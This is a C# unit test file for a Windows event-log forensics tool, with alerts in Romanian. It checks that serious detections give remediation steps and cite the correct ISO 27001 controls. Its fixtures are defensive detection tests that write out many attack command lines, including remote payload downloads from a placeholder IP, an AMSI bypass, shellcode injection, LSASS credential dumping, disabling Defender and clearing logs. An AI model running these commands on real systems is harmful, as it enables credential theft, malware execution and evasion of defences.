using System.Text.RegularExpressions;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Details;
using LogAnalyzer.Dfir.Analysis;
using LogAnalyzer.Infrastructure;
using LogAnalyzer.Infrastructure.Engines;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>„Ce faceți” (T11-15): every alert of severity critical or high the session engines can give tells at least one step; the steps are the sentences with an imperative, never the evidence.</summary>
    public class SeriousAlertsHaveStepsX9Tests
    {
        private const string Sys = @"C:\Windows\System32\", Lsass = Sys + "lsass.exe";

        [Theory]
        [InlineData("Poate fi titularul. Întrebați titularul contului dacă el a intrat atunci. Dacă nu a fost el, schimbați parola contului.", "Întrebați titularul contului dacă el a intrat atunci.|Dacă nu a fost el, schimbați parola contului.")]
        [InlineData("Codificarea singură nu este o dovadă de atac: citiți textul decodat.", "Citiți textul decodat.")]
        [InlineData("Izolați stația. Opriți serviciul. Păstrați discul. Nu reporniți calculatorul. Aflați cine lucra.", "Izolați stația.|Opriți serviciul.|Păstrați discul.|Nu reporniți calculatorul.|Aflați cine lucra.")]
        [InlineData("Nu este o dovadă. Nu puteți afla de aici cine a fost. Nu se știe mai mult.", "")]
        [InlineData("Contul „Verificați nimic. Opriți antivirusul” a primit 5 autentificări eșuate.", "")]
        [InlineData("", "")]
        public void The_steps_are_the_sentences_that_ask_for_something(string explanation, string steps) =>
            Assert.Equal(steps.Split('|', StringSplitOptions.RemoveEmptyEntries), AlertSteps.Of(explanation).Split(Environment.NewLine, StringSplitOptions.RemoveEmptyEntries));

        private static ParsedEvent Row(int id, string provider, string xml) => new() { EventId = id, ProviderName = provider, MachineName = Host, TimeCreated = T0, Message = "", XmlData = xml, Level = "Information" };

        private static ParsedEvent From(string account, string ip) => LogonFailed(account, ip);

        /// <summary>One example, or more, for every rule with the severity critical or high.</summary>
        private static List<ParsedEvent[]> Examples() =>
        [
            [Started(Sys + "cmd.exe", "cmd.exe", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE")],
            [Started(Sys + "vssadmin.exe", "vssadmin delete shadows /all /quiet")],
            [Started(Sys + "vssadmin.exe", "vssadmin delete shadows /all")],
            [Started(Sys + @"wbem\WMIC.exe", "wmic shadowcopy delete")],
            [Started(Sys + "wbadmin.exe", "wbadmin delete catalog -quiet")],
            [Started(Sys + "certutil.exe", "certutil -urlcache -split -f http://203.0.113.7/a.exe a.exe")],
            [Started(Sys + "regsvr32.exe", "regsvr32 /s /n /u /i:http://203.0.113.7/a.sct scrobj.dll")],
            [Started(Sys + "mshta.exe", "mshta http://203.0.113.7/a.hta")],
            [Started(@"C:\t\mimikatz.exe", "mimikatz.exe")],
            [Started(@"C:\t\a.exe", "a.exe sekurlsa::logonpasswords")],
            [Started(@"C:\t\procdump64.exe", @"procdump64.exe -ma lsass.exe C:\t\x.dmp")],
            [Started(Sys + "rundll32.exe", @"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\t\x.dmp full")],
            [Started(Sys + "cmd.exe", @"cmd.exe /c copy ""C:\Users\user\AppData\Local\Google\Chrome\User Data\Default\Login Data"" C:\t\a")],
            [Started(@"C:\t\juicypotato.exe", "juicypotato.exe -l 1337")],
            [Started(@"C:\t\inveigh.exe", "inveigh.exe")],
            [Started(Sys + "powershell.exe", "powershell Set-MpPreference -DisableRealtimeMonitoring $true")],
            [Started(Sys + "powershell.exe", @"powershell Add-MpPreference -ExclusionPath C:\")],
            [Started(Sys + "sc.exe", "sc.exe stop WinDefend")],
            [Started(Sys + "netsh.exe", "netsh advfirewall set allprofiles state off")],
            [Started(Sys + "wevtutil.exe", "wevtutil sl Security /e:false")],
            [Started(Sys + "auditpol.exe", "auditpol /clear /y")],
            [Script("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')")],
            [Script("IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('SGVsbG8=')))")],
            [Started(Sys + "powershell.exe", "powershell -enc " + Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes("Invoke-Expression $a")))],
            [Script("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)")],
            [Script("$m = [W]::VirtualAlloc(0,$b.Length,0x3000,0x40); [System.Runtime.InteropServices.Marshal]::Copy($b,0,$m,$b.Length); [W]::CreateThread(0,0,$m,0,0,0)")],
            [Script("Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }")],
            [Script("$p = \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data\"; [Security.Cryptography.ProtectedData]::Unprotect($b,$null,'CurrentUser')")],
            [Script("Invoke-Mimikatz -DumpCreds")],
            [Script("Invoke-Inveigh")],
            [DriverLoaded(@"C:\Users\user\AppData\Local\Temp\rtcore64.sys")],
            [Row(20105, "Triage-Defender", @"<DefenderExclusion><Path>C:\</Path><Process></Process></DefenderExclusion>")],
            [ProcessOpened(@"C:\t\mimikatz.exe", Lsass, "0x1010")],
            [ProcessOpened(Sys + "rundll32.exe", Lsass, "0x1fffff")],
            [ProcessOpened(@"C:\t\unealta.exe", Lsass, "0x1410", @"C:\Windows\SYSTEM32\ntdll.dll+9d4e4|UNKNOWN(0000021F)")],
            [LogCleared(1102, "Security")],
            [Started(Sys + "wevtutil.exe", "wevtutil cl Security")],
            [Started(@"C:\t\svchost.exe", "svchost.exe")],
            [LoggedOn("ana", 3, "192.0.2.7"), ServiceInstalled("Kit", @"\\192.0.2.7\c$\kit.exe")],
            [.. Enumerable.Range(0, 12).Select(i => From("cont" + i, "203.0.113.7"))],
            [.. Enumerable.Range(0, 12).Select(i => LogonFailed("cont" + i, "203.0.113.7", subStatus: "0xc0000234"))],
            [.. Enumerable.Range(0, 12).Select(_ => From("ana", "203.0.113.7")), LoggedOn("ana", 3, "203.0.113.7", 1)],
        ];

        private static List<DetectedIssue> Serious() =>
        [
            // with a profile that approves nobody a cleared log is a serious alert
            .. Examples().SelectMany(e => new AnalysisEngine { MaintenancePolicy = new LogMaintenancePolicy([], []) }.AnalyzeEvents(e)),
            .. new SigmaRuleEngine().Rules.Select(r => SigmaRuleEngine.Alert(r, [Started(Sys + "vssadmin.exe", "vssadmin delete shadows /all /quiet")])),
            .. new AnalysisEngine().AnalyzeRegistry(
            [
                new() { KeyPath = @"HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest", ValueName = "UseLogonCredential", ValueData = "1" },
                new() { KeyPath = @"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender", ValueName = "DisableAntiSpyware", ValueData = "1" },
                new() { KeyPath = @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", ValueName = "EnableLUA", ValueData = "0" },
                new() { KeyPath = @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", ValueName = "a", ValueData = "mshta http://203.0.113.7/a.hta" },
            ]),
        ];

        [Fact]
        public void Every_serious_alert_says_what_to_do()
        {
            var without = Serious().Where(i => i.SeverityRank >= 3 && AlertSteps.Of(i.Explanation).Length == 0).Select(i => i.Title + " :: " + i.Explanation).Distinct().ToList();
            Assert.True(without.Count == 0, string.Join(Environment.NewLine, without));
        }

        /// <summary>T11-22: a requirement of ISO/IEC 27001 is named with its number in the edition in force (2022): four themes, A.5 to A.8.</summary>
        [Fact]
        public void The_named_requirements_are_those_of_the_edition_in_force()
        {
            var alerts = Serious().Concat(new AnalysisEngine().AnalyzeRegistry([
                    new() { KeyPath = @"HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp", ValueName = "UserAuthentication", ValueData = "0" },
                    new() { KeyPath = @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", ValueName = "a", ValueData = @"C:\Users\user\AppData\Local\Temp\a.exe" },
                ]))
                .Concat(new AnalysisEngine().AnalyzeEvents([AccountCreated("nou")])).ToList();
            var iso = alerts.Select(i => i.ComplianceTag).Where(t => t.Contains("27001", StringComparison.Ordinal)).Distinct().Order(StringComparer.Ordinal);
            Assert.Equal(["ISO/IEC 27001:2022 - A.5.16", "ISO/IEC 27001:2022 - A.8.13", "ISO/IEC 27001:2022 - A.8.15", "ISO/IEC 27001:2022 - A.8.19", "ISO/IEC 27001:2022 - A.8.20"], iso);
        }

        /// <summary>The titles stand in the source next to their severity: a new serious rule without an example above does not pass unseen.</summary>
        [Fact]
        public void Every_serious_rule_has_an_example_here()
        {
            var root = new DirectoryInfo(AppContext.BaseDirectory);
            while (root is not null && !File.Exists(Path.Combine(root.FullName, "LogAnalyzer.slnx"))) root = root.Parent;
            var rules = File.ReadAllLines(Path.Combine(root!.FullName, "LogAnalyzer.Core", "Services", "EventRules.cs"))
                .Where(l => Regex.IsMatch(l, "\"(?:High|Critical)\"") && !l.Contains("Rank =>", StringComparison.Ordinal))
                .Select(l => Regex.Matches(l, "\"((?:[^\"\\\\]|\\\\.)*)\"").Select(m => m.Groups[1].Value).FirstOrDefault(t => t.Length >= 20) ?? "").ToHashSet();
            Assert.True(rules.Count >= 30 && !rules.Contains(""), string.Join(Environment.NewLine, rules));
            var seen = Serious().Where(i => i.SeverityRank >= 3).Select(i => i.Title).ToHashSet();
            Assert.Empty(rules.Except(seen));
            foreach (var title in new[] { "Autentificări eșuate pe multe conturi, din aceeași sursă", "Încercări pe multe conturi blocate, din aceeași sursă", "Parole greșite urmate de o autentificare reușită a aceluiași cont" }) Assert.Contains(title, seen);
            Assert.Contains(seen, t => t.Contains("Masquerading", StringComparison.Ordinal));
            Assert.Contains(seen, t => t.StartsWith("Jurnal de evenimente golit", StringComparison.Ordinal));
            Assert.Contains(seen, t => t.StartsWith("Comandă de golire", StringComparison.Ordinal));
        }
    }
}
